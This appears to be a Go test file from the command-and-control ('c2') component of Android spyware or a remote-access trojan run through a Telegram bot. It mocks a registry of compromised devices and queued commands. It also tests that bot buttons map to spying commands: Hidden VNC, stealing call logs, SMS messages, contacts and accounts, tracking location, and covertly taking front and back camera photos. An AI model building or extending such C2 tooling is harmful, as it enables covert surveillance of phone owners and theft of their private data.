package c2

import (
	"context"
	"sync"
	"testing"

	"github.com/stretchr/testify/require"
	"wuzengo/pkg/models"
)

// mockRegistry implements Registry for testing.
type mockRegistry struct {
	commands []*models.Command
	devices  map[string]*models.Device
	mu       sync.Mutex
}

func newMockRegistry() *mockRegistry {
	return &mockRegistry{
		commands: make([]*models.Command, 0),
		devices:  make(map[string]*models.Device),
	}
}

func (m *mockRegistry) CreateDevice(ctx context.Context, d *models.Device) error {
	m.mu.Lock()
	defer m.mu.Unlock()
	m.devices[d.UUID] = d
	return nil
}

func (m *mockRegistry) GetDevice(ctx context.Context, uuid string) (*models.Device, error) {
	m.mu.Lock()
	defer m.mu.Unlock()
	if d, ok := m.devices[uuid]; ok {
		return d, nil
	}
	return nil, ErrDeviceNotFound
}

func (m *mockRegistry) UpdateDevice(ctx context.Context, d *models.Device) error {
	m.mu.Lock()
	defer m.mu.Unlock()
	m.devices[d.UUID] = d
	return nil
}

func (m *mockRegistry) DeleteDevice(ctx context.Context, uuid string) error {
	m.mu.Lock()
	defer m.mu.Unlock()
	delete(m.devices, uuid)
	return nil
}

func (m *mockRegistry) ListDevices(ctx context.Context) ([]*models.Device, error) {
	m.mu.Lock()
	defer m.mu.Unlock()
	result := make([]*models.Device, 0, len(m.devices))
	for _, d := range m.devices {
		result = append(result, d)
	}
	return result, nil
}

func (m *mockRegistry) GetDeviceByThreadID(ctx context.Context, threadID int) (*models.Device, error) {
	m.mu.Lock()
	defer m.mu.Unlock()
	for _, d := range m.devices {
		if d.ThreadID == threadID {
			return d, nil
		}
	}
	return nil, ErrDeviceNotFound
}

func (m *mockRegistry) CreateCommand(ctx context.Context, c *models.Command) error {
	m.mu.Lock()
	defer m.mu.Unlock()
	m.commands = append(m.commands, c)
	return nil
}

func (m *mockRegistry) GetPendingCommand(ctx context.Context, deviceID string) (*models.Command, error) {
	m.mu.Lock()
	defer m.mu.Unlock()
	for _, c := range m.commands {
		if c.DeviceID == deviceID && !c.Delivered {
			return c, nil
		}
	}
	return nil, ErrCommandNotFound
}

func (m *mockRegistry) MarkCommandDelivered(ctx context.Context, commandID string) error {
	m.mu.Lock()
	defer m.mu.Unlock()
	for _, c := range m.commands {
		if c.ID == commandID {
			c.Delivered = true
			return nil
		}
	}
	return ErrCommandNotFound
}

func (m *mockRegistry) CleanupExpiredCommands(ctx context.Context) error {
	return nil
}

func (m *mockRegistry) GetStats(ctx context.Context) (map[string]int, error) {
	return map[string]int{}, nil
}

func (m *mockRegistry) Close() error {
	return nil
}

func (m *mockRegistry) GetCreatedCommands() []*models.Command {
	m.mu.Lock()
	defer m.mu.Unlock()
	result := make([]*models.Command, len(m.commands))
	copy(result, m.commands)
	return result
}

// TestTelegramBot_KeyboardMapping tests that each keyboard button maps to the correct CommandType.
func TestTelegramBot_KeyboardMapping(t *testing.T) {
	// Test cases: button text -> expected CommandType
	testCases := []struct {
		buttonText      string
		expectedCmdType models.CommandType
	}{
		{"🚀 Open Extended Control Panel", models.CmdUnknown}, // Not a direct command, handled specially
		{"💻 Hidden VNC", models.CmdVNC},
		{"📃 Get Call Logs", models.CmdCallLog},
		{"📩 Get All Messages", models.CmdAllSMS},
		{"👥 Get Contacts", models.CmdContacts},
		{"📱 Get All Apps", models.CmdApps},
		{"📍 Get Location", models.CmdLocation},
		{"📶 Get SIM Info", models.CmdSIMInfo},
		{"📸 Front Camera", models.CmdFrontCamera},
		{"📸 Back Camera", models.CmdBackCamera},
		{"👤 Get Account List", models.CmdAccounts},
		{"🖥️ Get System Info", models.CmdSystemInfo},
	}

	for _, tc := range testCases {
		t.Run(tc.buttonText, func(t *testing.T) {
			require.Equal(t, tc.expectedCmdType, mapButtonToCommandType(tc.buttonText),
				"button %q should map to %s", tc.buttonText, tc.expectedCmdType)
		})
	}
}
